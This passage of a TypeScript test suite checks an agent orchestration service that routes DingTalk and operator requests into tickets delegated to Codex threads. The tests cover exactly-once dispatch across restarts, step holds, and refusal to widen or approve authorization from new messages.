    expect(runtime.store.triggers.get(key('dingtalk', 'self-chat', 'hold-quote'))).toBeUndefined()
    // A bare 「等等」 holds the only step counting down.
    announce('step-b')
    expect(runtime.receiveDingTalk(dingTalkMessage('hold-bare', { addressed: 'direct', conversationId: 'self-chat', senderId: 'operator-me',
      text: '先别' }))).toBe('stored')
    expect(runtime.store.get(workStep(ticketId))).toMatchObject({ id: 'step-b', state: 'held' })
    announce('step-c')
    expect(await api('POST', `mate/tickets/${ticketId}/visible-step`, {stepId:'step-c'})).toMatchObject({body:{visible:false}})
    const due = currentStep(runtime.store,ticketId)!.dueAt
    await api('POST', `mate/tickets/${ticketId}/visible-step`, {stepId:'step-c'})
    expect(currentStep(runtime.store,ticketId)!.dueAt).toBe(due)
    expect(await api('POST', `mate/tickets/${ticketId}/hold-step`, { stepId: 'step-x' }))
      .toMatchObject({ status: 400 })
    expect(await api('POST', `mate/tickets/${ticketId}/hold-step`, { stepId: 'step-c' })).toMatchObject({ status: 200, body: { held: true } })
    expect(runtime.store.get(workStep(ticketId))).toMatchObject({ id: 'step-c', state: 'held', why: 'Mate' })
  })

  it('keeps the exact notice quote and never infers permission to forward', async () => {
    const workspace = await startDirect()
    const original = dingTalkMessage('notice-origin', { addressed: 'direct' })
    const ticketId = await acceptDirect(workspace, original)
    expect(runtime.receiveDingTalk(dingTalkMessage('own-notice', { addressed: 'direct',
      text: `${NOTICE_MARK}「测试环境排障」需要你回答：用哪个环境？` }))).toBe('duplicate')
    expect(runtime.store.triggers.get(key('dingtalk', original.conversationId, 'own-notice'))).toBeUndefined()
    runtime.store.set(sentNotice('notice-message'), { ticketId, conversationId: original.conversationId })
    const reply = dingTalkMessage('notice-reply', { addressed: 'direct', replyToMessageId: 'notice-message', text: '用测试环境' })
    expect(runtime.receiveDingTalk(reply)).toBe('stored')
    await runtime.idle()
    const replyId = key('dingtalk', original.conversationId, 'notice-reply')
    expect(runtime.store.triggers.get(replyId)?.meta).toMatchObject({ quotedMessageId: reply.replyToMessageId })
    expect(runtime.store.triggers.disposition(replyId)?.fanout).toEqual([])
  })

  it('preserves a filtered decision when the listener repeats a message', async () => {
    await startDirect()
    const settings = runtime.store.settings()
    runtime.store.saveSettings({ ...settings, sources: { ...settings.sources, dingtalk: { enabled: false, config: {} } } })
    const event = dingTalkMessage('filtered')
    expect(runtime.receiveDingTalk(event)).toBe('filtered')
    runtime.store.saveSettings(settings)
    expect(runtime.receiveDingTalk(event)).toBe('filtered')
    expect(runtime.store.tickets.list()).toEqual([])
  })

  it('ends a retired HiFox ticket on startup and keeps a reply to it from reopening it', async () => {
    const at = '2026-11-28T00:00:00.000Z'
    const actor = { source: 'dingtalk', id: 'pilot-alice' }
    const channel = { source: 'dingtalk', thread: 'dingtalk:legacy-thread', address: { conversationId: 'pilot-chat', messageId: 'legacy' } }
    runtime.store.threads.save({ key: channel.thread, ref: { source: 'dingtalk', id: 'legacy-thread' }, createdAt: at,
      subscriptions: ['legacy'], pending: [], correlated: [], meta: {} })
    runtime.store.tickets.save(({ id: 'legacy', matterId:historicalOwner('legacy',at),title: '旧卡', decisionId: 'legacy', createdAt: at, updatedAt: at, channels: [channel],
      origin: { triggerId: 'legacy', triggerIds: ['legacy'] },
      brief:{goal:'旧卡',request:'旧卡',doneWhen:['check'],evidence:['legacy']},
      mandate: { grant:{source:'legacy',version:'old',workspace:directory,dedicated:false},actor, basis: { via: 'listed' }, strength: 'explicit', scope: '旧卡', policyVersion: 'v' },
      inputs: [], undelivered: [], assignments: [{ id: 'legacy-a', createdAt: at, state: 'running', startedAt: at }],
      executionTarget: 'hifox', hiFoxAgent: { space: 'space', agentId: 'agent' } }) as never)
    await startDirect()
    expect(runtime.store.tickets.get('legacy')).toMatchObject({ ended: { outcome: 'stopped' }, assignments: [{ state: 'ended' }] })
    expect(runtime.store.tickets.get('legacy')).not.toHaveProperty('executionTarget')
    expect(runtime.store.threads.get(channel.thread)?.subscriptions).toEqual([])
    expect((await api('GET', 'tickets/legacy')).body).not.toHaveProperty('hifox')
  })
})

it('keeps two separately authorized deliveries on one matter across the panel and Mate',async()=>{
  const workspace=await startDirect({},'已核对，等待验收。')
  const first=await acceptDirect(workspace,dingTalkMessage('inspect',{text:'排查混剪上传卡住'}),'排查混剪上传')
  await runtime.idle()
  const owner=runtime.store.tickets.get(first)!.matterId!
  expect(runtime.store.db.prepare('SELECT ticket,turn FROM matter_dispatch WHERE matter=?').all(owner))
    .toMatchObject([{ticket:first,turn:'turn-0'}])
  const message=dingTalkMessage('verify',{text:'请单独核对混剪上传的兼容性'})
  runtime.engine.acceptReview(first,Date.parse(runtime.store.tickets.get(first)!.updatedAt))
  await acceptDirect(workspace,message,'核对兼容性',owner)
  await runtime.idle()
  const children=runtime.store.tickets.list().filter(t=>t.matterId===owner)
  expect(children).toHaveLength(2)
  const list=await api('GET','works')
  expect(list.body).toMatchObject({version:2,items:[{kind:'matter',id:owner,ticketCount:2}]})
  const detail=await api('GET','works/'+owner)
  expect(detail.status).toBe(200)
  expect(detail.body).toMatchObject({aggregate:{id:owner,tickets:expect.arrayContaining(children.map(t=>expect.objectContaining({id:t.id})))}})
  const mate=await api('GET','mate/snapshot')
  expect(mate.body).toMatchObject({version:2,tickets:[{matterId:owner}],linkedTickets:[{matterId:owner},{matterId:owner}]})
})

it('reconciles an accepted Codex input after a lost send receipt without a second send', async()=>{
  const workspace=await startDirect({},'已核对，等待验收。',true)
  const id=await acceptDirect(workspace)
  await runtime.idle()
  const before=runtime.store.tickets.get(id)!
  const db=runtime.store.db
  const binding=JSON.parse(String(db.prepare('SELECT value FROM codex_ticket_binding WHERE ticket=?').get(id)?.value))
  await runtime['collection'].assessment!.tick()
  const feed=await runTool(runtime.masterId,'changes_list',{}) as any
  for(const event of feed.result.items){
    const result=await runTool(runtime.masterId,'route_commit',{commandId:event.id,reason:'已核对执行状态',expected:{policy:feed.policy,events:{[event.id]:event.version}},changes:[{op:'ignore',event:event.id}]})
    expect(result).toMatchObject({result:{state:'applied'}})
  }
  const queued=runtime.engine.note(id,'补充一个测试样本')
  await api('POST','mate/steps/approve',{workId:id,stepId:currentStep(runtime.store,id)!.id})
  await runtime.idle()
  const calls=join(directory,'codex-direct-calls.jsonl')
  const sent=readFileSync(calls,'utf8').trim().split('\n')
  expect(sent).toHaveLength(2)
  const prompt=JSON.parse(sent[1]!).prompt
  const operation=prompt.match(/Dispatch ([a-f0-9-]+)\./)[1]
  // Restore the local state at the durable pre-send boundary, keeping the bridge's received turn.
  runtime.store.atomic(()=>{
    runtime.store.tickets.save(queued)
    db.prepare('UPDATE codex_ticket_binding SET value=? WHERE ticket=?').run(JSON.stringify({...binding,state:'running',
      current:{id:operation,assignment:before.assignments.at(-1)!.id,prompt,inputs:queued.undelivered,creating:false}}),id)
    db.prepare("UPDATE matter_dispatch SET state='unknown',turn=NULL WHERE id=?").run(operation)
  })
  await restart(runtime.machine)
  await runtime.ready
  await runtime.idle()
  expect(readFileSync(calls,'utf8').trim().split('\n')).toHaveLength(2)
  expect(runtime.store.tickets.get(id)?.undelivered).toEqual([])
  expect(runtime.store.db.prepare('SELECT turn,state FROM matter_dispatch WHERE id=?').get(operation)).toMatchObject({turn:'turn-1',state:'completed'})
})

describe('native Main delegation', () => {
  const request = '排查一下商户端的日志报错吧，看着报了很久了'
  const prompt = () => ({role:'user',id:crypto.randomUUID(),source:{kind:'user',rpcId:crypto.randomUUID(),clientTimeZone:'Asia/Shanghai'},
    content:[{type:'text',text:request}]})
  const invoke = (name:string,args:object={}) => drive(runtime['inbox'],name,args)
  function enter(message=prompt(), live=true, time?:number) {
    const agent=agents.get(runtime.masterId)!, ctx=runtime["ctx"]
    const event=(type:string,data:unknown)=>ctx.emit('session/event',agent.session as never,{type,data,time:time??Date.now(),surfaceOp:'append'} as never)
    if(live) ctx.emit('agent/inbox/inserted',{agent,message} as never)
    event('turn/start',{turn:224})
    if(live) ctx.emit('agent/inbox/claimed',{agent,message,turn:224} as never)
    event('step/start',{turn:224,step:1})
    event('user/message',message)
    event('user/message',{...prompt(),source:{kind:'time-context',form:'snapshot'}})
    return message
  }
  it('keeps a synchronous queue-to-steer move exactly once without reviving a cancelled or edited message', async()=>{
    await (await restart()).ready
    await invoke('changes_list')
    const inbox=runtime['inbox']
    const count=()=>runtime.store.db.prepare('select count(*) n from main_message').get()!.n
    const moved=prompt()
    inbox.inserted(moved)
    inbox.discarded(moved.id)
    enter(moved)
    await Promise.resolve()
    expect(count()).toBe(1)
    enter(moved)
    const dropped=prompt()
    inbox.inserted(dropped)
    inbox.discarded(dropped.id)
    await Promise.resolve()
    enter(dropped)
    const edited=prompt()
    inbox.inserted(edited)
    inbox.discarded(edited.id)
    enter({...edited,content:[{type:'text',text:'different'}]})
    expect(count()).toBe(1)
  })
  async function latest(ref?:string){
    const {policy,result}=await invoke('messages_search')
    const event=ref??result.items.find((r:any)=>r.source==='superagent')?.id
    const v=(await invoke('evidence_read',{event})).result
    return {policy,result:{event,request:v.text,version:v.version,recentMatters:(await invoke('matters_search',{event})).result.items}}
  }
  async function plan(workspace:string, existing=true, goal='排查异常') {
    expect(runtime.store.settings().executor.autonomy).toBeUndefined()
    const {policy}=await invoke('changes_list')
    const create={op:'create',local:'task',title:'商户端异常告警'}
    const prior=existing ? (await invoke('route_commit',{commandId:'plan',expected:{policy},reason:'已有告警',
      changes:[create,{op:'update',matter:'task',action:'act'}]})).result : undefined
    if(prior) {
      expect(prior.execution).toBe('no_execution_started')
      runtime.store.set(workChats(prior.locals.task),[{threadId:'unrelated',workspace,at:from,by:'judgment',role:'reference'}])
    }
    enter()
    const {result}=await latest()
    expect(result.request).toEqual(request)
    const matter=prior?.locals.task??'task'
    if(prior) expect(result.recentMatters).toContainEqual(expect.objectContaining({id:matter}))
    const matters=prior ? {[matter]:result.recentMatters.find((m:any)=>m.id===matter).revision} : undefined
    return {commandId:'owner-open',expected:{policy,events:{[result.event]:result.version},matters},
      reason:'补充证据',changes:[...(existing?[]:[create]),{op:'attach',matter,event:result.event},{op:'open',matter,evidence:[{event:result.event}],
        targetRef:workspace,goal,doneWhen:['给出原因和证据']}]}
  }
  it('recovers an open recorded after update before turn end without scheduling a second ticket',async()=>{
    const c=await plan(await startDirect({},'已核对',true))
    const [attach,open]=c.changes
    if(!open || !('matter' in open))throw Error('missing plan')
    const {matter,...action}=open
    const {result,followups,session}=await drive(runtime['inbox'],'route_commit',{
      ...c,changes:[attach,{op:'update',matter,progress:'核对目标'}]
    },{followups:[[action]],interruptBeforeEnd:true})
    expect(result.state).toBe('applied')
    expect(followups).toMatchObject([{state:'applied',execution:'operations_recorded'}])
    await runtime.idle()
    expect(runtime.store.db.prepare('SELECT 1 FROM worker_delivery WHERE session=? AND ended IS NULL').get(session)).toBeTruthy()
    await startDirect({},'已核对',true)
    const inbox=runtime['inbox']
    const recovered:any[]=[]
    inbox.workers.send=async(b,n,guard,accepted)=>{
      guard()
      if(b.prior)return 'resume'
      accepted()
      modelInput(inbox,b,n)
      const card=JSON.parse(n)
      if(card.recovery)recovered.push(card)
      inbox.workers.end(b.session,'completed')
    }
    await inbox.drainWorkers()
    expect(recovered[0]?.recovery.receipts).toMatchObject([{id:followups[0].operations[0].operation}])
    expect(runtime.store.tickets.list()).toHaveLength(1)
    expect(runtime.store.db.prepare('SELECT id FROM matter_dispatch').all()).toHaveLength(1)
    expect(readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8').trim().split('\n')).toHaveLength(1)
  })
  it('uses all and only the fragments assigned to the target matter',async()=>{
    const c=await plan(await startDirect({},'调查完毕',true))
    const [attach,open]=c.changes
    const result=(await invoke('route_commit',{...c,changes:[
      {op:'create',local:'other',title:'独立工作'},
      {...attach,end:3},{...attach,start:3,end:5,matter:'other'},{...attach,start:5},open,
    ]})).result
    expect(result.state,result.reason).toBe('applied')
    const auth=runtime.store.tickets.list()[0]!.mandate.authorization!
    expect(auth.facts.map(f=>f.text)).toEqual([request.slice(0,3),request.slice(5)])
    expect(auth.facts.every(f=>f.event===Object.keys(c.expected.events)[0])).toBe(true)
  })
  it.each([true,false])('selects one of several linked chats only with matching turn ownership %s',async allowed=>{
    const workspace=await startDirect({},'完成',true)
    const c=await plan(workspace)
    const matter=Object.keys(c.expected.matters!)[0]!
    const links=workChats(matter)
    runtime.store.set(links,[...runtime.store.get(links)!,{workspace,threadId:DIRECT_THREAD,by:'judgment',at:from,role:'reference'}])
    const calls=join(directory,'codex-direct-calls.jsonl')
    writeFileSync(calls,JSON.stringify({name:'initial',prompt:'前次工作'})+'\n')
    const end=Date.now()-1000
    vi.spyOn(runtime['collection'],'codexBusinessTurns').mockResolvedValue([
      {id:'turn-0',by:'dsh',status:'completed',startedAt:end-1000,endedAt:end,text:'前次工作',items:[]}])
    const owns=vi.spyOn(runtime['collection'].assessment!,'ownsTurn').mockResolvedValue(allowed)
    const {result}=await invoke('route_commit',{...c,changes:[c.changes[0],{...c.changes[1],targetRef:DIRECT_THREAD}]})
    expect(owns).toHaveBeenCalledWith(DIRECT_THREAD,'turn-0',matter)
    expect(result).toMatchObject({state:allowed?'applied':'rejected'})
    await runtime.idle()
    const sends=readFileSync(calls,'utf8').trim().split('\n').map(s=>JSON.parse(s).name)
    expect(sends).toEqual(allowed?['initial','send_to_codex_thread']:['initial'])
  })
  async function editWork(commandId:string,matter:string,changes:object[]){
    const {result:r,policy}=await latest()
    return (await invoke('route_commit',{commandId,reason:'已核对进展',expected:{policy,
      events:{[r.event]:r.version},matters:{[matter]:r.recentMatters.find((m:any)=>m.id===matter).revision}},
      changes:changes.map(op=>({matter,...op}))})).result
  }
  it('closes a replacement plan after acceptance while retaining stopped history',async()=>{
    const c=await plan(await startDirect({},'已核对样本',true))
    const second={...c.changes[1],goal:'整理影响范围'}
    expect((await invoke('route_commit',{...c,changes:[...c.changes,second]})).result.state).toBe('applied')
    await runtime.idle()
    const ts=runtime.store.tickets.list()
    const old=ts.find(t=>t.title!==second.goal)!, current=ts.find(t=>t.title===second.goal)!, matter=old.matterId!
    expect(await editWork('stop-old',matter,[{op:'stop',ticket:old.id,assignment:old.assignments.at(-1)!.id}])).toMatchObject({state:'applied'})
    const {result,followups}=await drive(runtime['inbox'],'route_commit',{
      commandId:'early',reason:'核对剩余交付',changes:[{op:'close',matter}]
    },{followups:[[{op:'accept',ticket:current.id,assignment:current.assignments.at(-1)!.id}],[{op:'close'}]]})
    expect(result.state).toBe('rejected')
    expect(followups).toMatchObject([{state:'applied'},{state:'applied'}])
    expect(runtime.store.tickets.get(old.id)?.ended).toMatchObject({outcome:'stopped',by:'worker',reason:'已核对进展'})
  })
  it('holds a local note behind the unsent batch and cancels both on stop',async()=>{
    const c=await plan(await startDirect({},undefined,true))
    const schedule=vi.spyOn(runtime['executor'],'start').mockImplementation(()=>{})
    expect((await invoke('route_commit',c)).result.state).toBe('applied')
    const t=runtime.store.tickets.list()[0]!
    const rows=()=>runtime.store.db.prepare('SELECT state,batch FROM matter_dispatch ORDER BY rowid').all()
    const original=rows()[0]
    runtime.engine.note(t.id,'面板追加')
    expect(rows()).toMatchObject([original!,{state:'queued'}])
    expect(runtime.store.tickets.get(t.id)?.undelivered).toEqual(t.undelivered)
    runtime.engine.stopTicket(t.id,'停止')
    expect(rows()).toMatchObject([{state:'cancelled'},{state:'cancelled'}])
    schedule.mockRestore()
  })
  it.each(['running','unknown'])('returns queued supplements for review after %s reaches terminal across restart',async state=>{
    const calls=join(directory,'codex-direct-calls.jsonl')
    if(state==='unknown') writeFileSync(calls+'.unknown','')
    const c=await plan(await startDirect({},undefined,true))
    expect((await invoke('route_commit',c)).result.state).toBe('applied')
    await runtime.idle()
    const t=runtime.store.tickets.list()[0]!,matter=t.matterId!
    const rows=()=>runtime.store.db.prepare('SELECT kind,state,reason FROM matter_dispatch ORDER BY rowid').all()
    expect(rows()).toMatchObject([{state}])
    for(const text of ['材料甲','材料乙']){
      enter({...prompt(),content:[{type:'text',text}]})
      const {result:r}=await latest()
      const op={op:'supply',ticket:t.id,evidence:[{event:r.event}],assignment:t.assignments.at(-1)!.id}
      expect(await editWork(text,matter,[{op:'attach',event:r.event},op])).toMatchObject({state:'applied',operations:[{state:'queued'}]})
      expect(await editWork(text+'重复',matter,[op])).toMatchObject({state:'rejected'})
    }
    expect(rows()).toMatchObject([{state},{state:'queued'},{state:'queued'}])
    expect(readFileSync(calls,'utf8').trim().split('\n')).toHaveLength(1)
    await (await restart(runtime.machine,null)).ready
    writeFileSync(calls+'.result','已完成')
    runtime['executor'].start(t,t.assignments.at(-1)!)
    await runtime.idle()
    expect(rows()).toMatchObject([{state:'completed'},{state:'held'},{state:'held'}])
    expect(readFileSync(calls,'utf8').trim().split('\n')).toHaveLength(1)
    expect(runtime.store.db.prepare("SELECT count(*) n FROM matter_event WHERE value->>'$.reason' LIKE '相关执行%'").get()?.n).toBe(2)
  })
  it.each([
    {existing:true,goal:'排查异常'}, {existing:false,goal:'编写操作文档'}, {existing:true,goal:'修复异常并验证'},
  ])('delegates $goal through the same Codex entry point exactly once',async ({existing,goal})=>{
    const time=vi.spyOn(Date,'now').mockReturnValue(Date.now())
    const workspace=await startDirect({},'已核对样本',true)
    const command=await plan(workspace,existing,goal)
    const target=command.changes.at(-1)!
    const inspected=(await invoke('targets_inspect',{targetRef:workspace,...(existing && 'matter' in target ? {matter:target.matter}:{})})).result
    expect(inspected.dispatch.level).toBe('direct')
    time.mockReturnValue(Date.now()+300000)
    const schedule=vi.spyOn(runtime['executor'],'start').mockImplementation(()=>{})
    const {result}=await invoke('route_commit',command)
    schedule.mockRestore()
    expect(result).toMatchObject({state:'applied',operations:[{state:'accepted'}]})
    const attempt=runtime.store.db.prepare('SELECT request,session,notice FROM worker_delivery WHERE decision=?').get(result.decisionId)!
    const worker=runtime['inbox'].tools(String(attempt.session)).find(t=>t.name==='matter_commit')!
    const {matter:_,...change}=target as any
    const again=await worker.execute({reason:command.reason,changes:[change]},new AbortController().signal,command.commandId)
    expect(again).toEqual({...result,locals:{}})
    expect((await invoke('route_commit',{...command,commandId:'duplicate'})).result.state).toBe('rejected')
    const t=runtime.store.tickets.list()[0]!
    expect(t.mandate).toMatchObject({basis:{via:'scope'},scope:goal,grant:{workspace}})
    expect(currentStep(runtime.store,t.id)).toBeFalsy()
    const agent=agents.get(runtime.masterId)!
    runtime['ctx'].emit('session/event',agent.session as never,{type:'turn/end',data:{turn:224,reason:{kind:'completed'}}} as never)
    enter({...prompt(),content:[{type:'text',text:'今天还有哪些事？'}]})
    runtime['executor'].start(t,t.assignments.at(-1)!)
    await runtime.effects.idle('codex-executor')
    await runtime.idle()
    expect(runtime.store.db.prepare('SELECT state,turn,reason FROM matter_dispatch').all()).toMatchObject([{state:'completed',turn:'turn-0'}])
    expect(readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8').trim().split('\n')).toHaveLength(1)
    const sent=JSON.parse(readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8'))
    expect(sent.name).toBe('start_codex_thread')
    expect(sent.prompt).toContain(goal)
    expect(sent.prompt).not.toContain('Only execute this plan')
    expect(sent.prompt).toContain(request)
    const returned=runtime.store.tickets.get(t.id)!
    expect(returned.assignments.at(-1)?.report?.summary).toContain('已核对样本')
    expect(!!returned.mandate.authorization).toBe(true)
    const receipt=(await invoke('operations_get',{id:result.operations[0].operation})).result
    expect(receipt).not.toHaveProperty('expected')
    expect(receipt).toMatchObject({state:'completed',turn:'turn-0',matter:t.matterId,reportEvidence:{report:t.id},
      assignment:returned.assignments.at(-1)!.id})
    expect((await invoke('route_commit',{commandId:'qa-accept',reason:'验收本次交付',
      changes:[{op:'accept',ticket:t.id,matter:t.matterId,assignment:receipt.assignment}]})).result.state).toBe('applied')
    // A completed ticket can no longer execute under the new settings, but remains readable.
    configure(workspace,'remind')
    expect((await api('GET','works/'+t.matterId)).status).toBe(200)
    expect((await api('GET','works/'+t.id)).status).toBe(200)
    const deny=vi.spyOn(runtime['collection'].assessment!,'inaccessible').mockReturnValue(new Set([t.matterId!]))
    try {
      expect((await api('GET','works/'+t.matterId)).status).toBe(403)
      expect((await api('GET','works/'+t.id)).status).toBe(403)
    } finally { deny.mockRestore() }
  })
  it('keeps a user constraint in the goal without a second dispatch channel',async()=>{
    const goal='核对现状，只给结论，不修改项目'
    const c=await plan(await startDirect({},'已核对',true),true,goal)
    expect((await invoke('route_commit',c)).result.state).toBe('applied')
    await runtime.idle()
    const sent=JSON.parse(readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8'))
    expect(sent.name).toBe('start_codex_thread')
    expect(sent.prompt).toContain(goal)
  })
  it('rejects retired action selectors on work orders',async()=>{
    const workspace=await startDirect({},undefined,true)
    const c=await plan(workspace)
    for(const selected of ['read','develop']){
      const changes=[c.changes[0],{...c.changes[1],actions:[selected]}]
      await expect(async()=>invoke('route_commit',{...c,changes})).rejects.toThrow('actions')
    }
    expect(runtime.store.tickets.list()).toHaveLength(0)
    expect(existsSync(join(directory,'codex-direct-calls.jsonl'))).toBe(false)
  })
  it.each(['changed','paused','restricted'])('rechecks %s authorization after acceptance',async kind=>{
    const time=vi.spyOn(Date,'now').mockReturnValue(Date.now())
    const workspace=await startDirect({},'未授权',true)
    const schedule=vi.spyOn(runtime['executor'],'start').mockImplementation(()=>{})
    const {result}=await invoke('route_commit',await plan(workspace,false))
    expect(result.state).toBe('applied')
    const t=runtime.store.tickets.list()[0]!
    if(kind==='restricted') await runtime.settings.save('executor',{
      ...runtime.store.settings().executor, autonomy:{version:0,ceiling:'direct',
        rules:[{workspace,environment:'local',action:'dispatch',level:'remind'}]},
    },runtime.store.blockRevision('executor'),'panel')
    if(kind==='changed') runtime.store.db.exec("UPDATE assessment_input SET version='changed'")
    if(kind==='paused') {
      await runtime.settings.pause(true,'panel')
      await runtime.settings.pause(false,'panel')
    }
    schedule.mockRestore()
    runtime['executor'].start(t,t.assignments.at(-1)!)
    time.mockReturnValue(Date.now()+1000)
    await runtime.effects.idle('codex-executor')
    expect(runtime.store.db.prepare('SELECT state,reason FROM matter_dispatch').get()).toMatchObject({
      state:'held',reason:expect.any(String)})
    expect(existsSync(join(directory,'codex-direct-calls.jsonl'))).toBe(false)
  })

  it('binds only authored text when the owner includes a screenshot',async()=>{
    await (await restart()).ready
    enter({...prompt(),content:[{type:'text',text:'看一下'}, {type:'image',url:'data:image/png;base64,AA=='},
      {type:'text',text:'这个异常'}]} as any)
    expect((await latest()).result.request).toBe('看一下\n这个异常')
    enter({...prompt(),content:[{type:'image',url:'data:image/png;base64,AA=='}]} as any)
    expect((await invoke('messages_search')).result.items).toHaveLength(1)
  })
  it('splits independent goals under one owner request without repeating a dispatch',async()=>{
    const workspace=await startDirect({},'已核对样本',true)
    const c=await plan(workspace)
    const second={...c.changes[1],goal:'整理影响范围'}
    const {result}=await invoke('route_commit',{...c,changes:[...c.changes,second]})
    expect(result).toMatchObject({state:'applied'})
    expect(result.operations).toHaveLength(2)
    expect(new Set(runtime.store.tickets.list().map(t=>t.matterId)).size).toBe(1)
    expect(runtime.store.tickets.list()).toHaveLength(2)
  })
  it.each(['answer','retry'])('delivers an explicit owner %s to the same Codex thread',async op=>{
    const final=op==='answer'?'需补充信息。\nDSH_QUESTION {"requiresApproval":false,"question":"哪个环境？"}':''
    const workspace=await startDirect({},final,true)
    const {result}=await invoke('route_commit',await plan(workspace))
    expect(result.state).toBe('applied')
    await runtime.idle()
    const t=runtime.store.tickets.list()[0]!
    if(op==='answer'){
      expect(t.attention?.question).toBe('哪个环境？')
      expect(await api('POST',`mate/tickets/${t.id}/answer`,{updatedAtMs:Date.parse(t.updatedAt),text:'测试环境'}))
        .toMatchObject({status:200,body:{answered:true}})
    } else {
      expect(t.assignments.at(-1)?.report?.state).toBe('blocked')
      runtime.engine.retryTicket(t.id)
    }
    await runtime.idle()
    expect(runtime.store.db.prepare('SELECT state,reason FROM matter_dispatch ORDER BY rowid').all())
      .toMatchObject([{state:'completed'},{state:'completed'}])
    const calls=readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8').trim().split('\n')
    expect(calls).toHaveLength(2)
    expect(JSON.parse(calls[1]!).name).toBe('send_to_codex_thread')
  })
  it.each(['note','supply','continue'])('resumes the delegated ticket through %s without Mate',async op=>{
    const workspace=await startDirect({},'等待样本。\nDSH_WAITING {"for":"提供方","what":"样本"}',true)
    const {result}=await invoke('route_commit',await plan(workspace))
    expect(result.state).toBe('applied')
    await runtime.idle()
    const t=runtime.store.tickets.list()[0]!
    expect(t.assignments.at(-1)?.report?.state).toBe('waiting')
    if(op==='note') runtime.engine.note(t.id,'补充样本 A')
    else {
      enter({...prompt(),content:[{type:'text',text:'补充样本 A'}]})
      const {result:r,policy}=await latest()
      const matter=t.matterId!
      const {result:next}=await invoke('route_commit',{commandId:'more',reason:'补证',expected:{policy,
        events:{[r.event]:r.version},matters:{[matter]:r.recentMatters.find((m:any)=>m.id===matter).revision}},
        changes:[{op:'attach',matter,event:r.event},{op,evidence:[{event:r.event}],matter,ticket:t.id,assignment:t.assignments.at(-1)!.id}]})
      expect(next).toMatchObject({state:'applied'})
    }
    await runtime.idle()
    expect(runtime.store.db.prepare('SELECT state,reason FROM matter_dispatch ORDER BY rowid').all())
      .toMatchObject([{state:'completed'},{state:'completed'}])
    const calls=readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8').trim().split('\n')
    expect(calls).toHaveLength(2)
    expect(JSON.parse(calls[1]!).name).toBe('send_to_codex_thread')
    expect(JSON.parse(calls[1]!).prompt).toContain('补充样本 A')
  })
  it('keeps Worker and delivery observers through live Main rotation and releases both on shutdown',async()=>{
    await startDirect()
    const inbox=runtime['inbox'],sessions=runtime.sessions,ctx=runtime['ctx']
    const old=runtime.masterId
    await inbox['rotate']()
    expect(runtime.masterId).not.toBe(old)
    expect(agents.get(old)?.cancel).toHaveBeenCalled()
    expect(tools.get(old)?.size).toBe(0)
    const matter=historicalOwner('after-rotation',new Date().toISOString())
    const id=String(runtime.store.db.prepare('SELECT session FROM matter_worker WHERE matter=?').get(matter)?.session)
    const worker=await sessions.ensure(id,directory,'Worker')
    const idle=vi.spyOn(inbox.workers,'idle').mockImplementation(()=>{})
    const status=()=>ctx.emit('agent/status',{agent:worker,status:'idle'} as never)
    const received=async(request:string)=>{
      await sessions.prompt(worker,request,'evidence','steer')
      const data=agents.get(id)!.inbox.nextStep.pop()!
      ctx.emit('session/event',worker.session,{type:'user/message',data} as never)
      return sessions.position(worker,request)
    }
    status()
    expect(idle).toHaveBeenCalledOnce()
    expect(await received('after')).toBe('seen')
    sessions.dispose()
    status()
    expect(idle).toHaveBeenCalledOnce()
    expect(await received('disposed')).toBe('missing')
    expect(tools.get(id)?.size).toBe(0)
  })
  it('rotates obsolete Main history once and recovers an interrupted native turn as pending evidence',async()=>{
    const c=await plan(await startDirect({},'已核对',true))
    const old=runtime.masterId
    const original=(await latest()).result
    runtime.store.set(KV.runtime.routingContext,'obsolete')
    await (await restart(runtime.machine,null)).ready
    const fresh=runtime.masterId
    expect(fresh).not.toBe(old)
    expect((await invoke('changes_list')).result.items).toContainEqual(expect.objectContaining({id:original.event}))
    expect((await invoke('messages_search')).result.items).toContainEqual(expect.objectContaining({id:original.event,currentTurn:false}))
    expect((await invoke('route_commit',c)).result.state).toBe('rejected')
    await (await restart(runtime.machine,null)).ready
    expect(runtime.masterId).toBe(fresh)
    expect(runtime.store.tickets.list()).toHaveLength(0)
  })
  it('recovers a verified request across turns and restart without treating history as a new command',async()=>{
    const c=await plan(await startDirect({},'已核对',true))
    const original=(await latest()).result
    enter({...prompt(),content:[{type:'text',text:'今天有哪些进展？'}]})
    expect((await latest()).result.event).not.toBe(original.event)
    await (await restart(runtime.machine,null)).ready
    const history=(await invoke('messages_search')).result
    expect(history.items).toContainEqual(expect.objectContaining({id:original.event}))
    const recalled=(await latest(original.event)).result
    expect(recalled).toMatchObject({version:original.version,request})
    expect((await invoke('route_commit',{...c,commandId:'tampered',expected:{...c.expected,events:{[original.event]:'fake'}}})).result.state).toBe('rejected')
    expect((await invoke('route_commit',c)).result.state).toBe('applied')
    await runtime.idle()
    expect(runtime.store.tickets.list()).toHaveLength(1)
    expect((await invoke('route_commit',{...c,commandId:'again'})).result.state).toBe('rejected')
    expect(readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8').trim().split('\n')).toHaveLength(1)
  })
  it('does not let a new message widen an answer or approve an operation',async()=>{
    const c=await plan(await startDirect({},'需确认。\nDSH_QUESTION {"requiresApproval":true,"question":"允许修改？"}',true))
    expect((await invoke('route_commit',c)).result.state).toBe('applied')
    await runtime.idle()
    const t=runtime.store.tickets.list()[0]!
    enter({...prompt(),content:[{type:'text',text:'直接修并发布'}]})
    const {result:r}=await latest()
    expect(await editWork('more',t.matterId!,[{op:'attach',event:r.event},{op:'supply',ticket:t.id,assignment:t.assignments[0]!.id,evidence:[{event:r.event}]}])).toMatchObject({state:'rejected'})
    expect(runtime.store.tickets.get(t.id)?.mandate).toEqual(t.mandate)
    expect(runtime.store.tickets.get(t.id)?.brief).toEqual(t.brief)
    expect(readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8').trim().split('\n')).toHaveLength(1)
  })
  it('lets the matter Worker reject a result and prevents accepting the rejected report again',async()=>{
    const c=await plan(await startDirect({},'缺少验收用例',true))
    expect((await invoke('route_commit',c)).result.state).toBe('applied')
    await runtime.idle()
    const t=runtime.store.tickets.list()[0]!,matter=t.matterId!
    const op={ticket:t.id,assignment:t.assignments.at(-1)!.id}
    expect(await editWork('reject',matter,[{...op,op:'reject'}])).toMatchObject({state:'applied'})
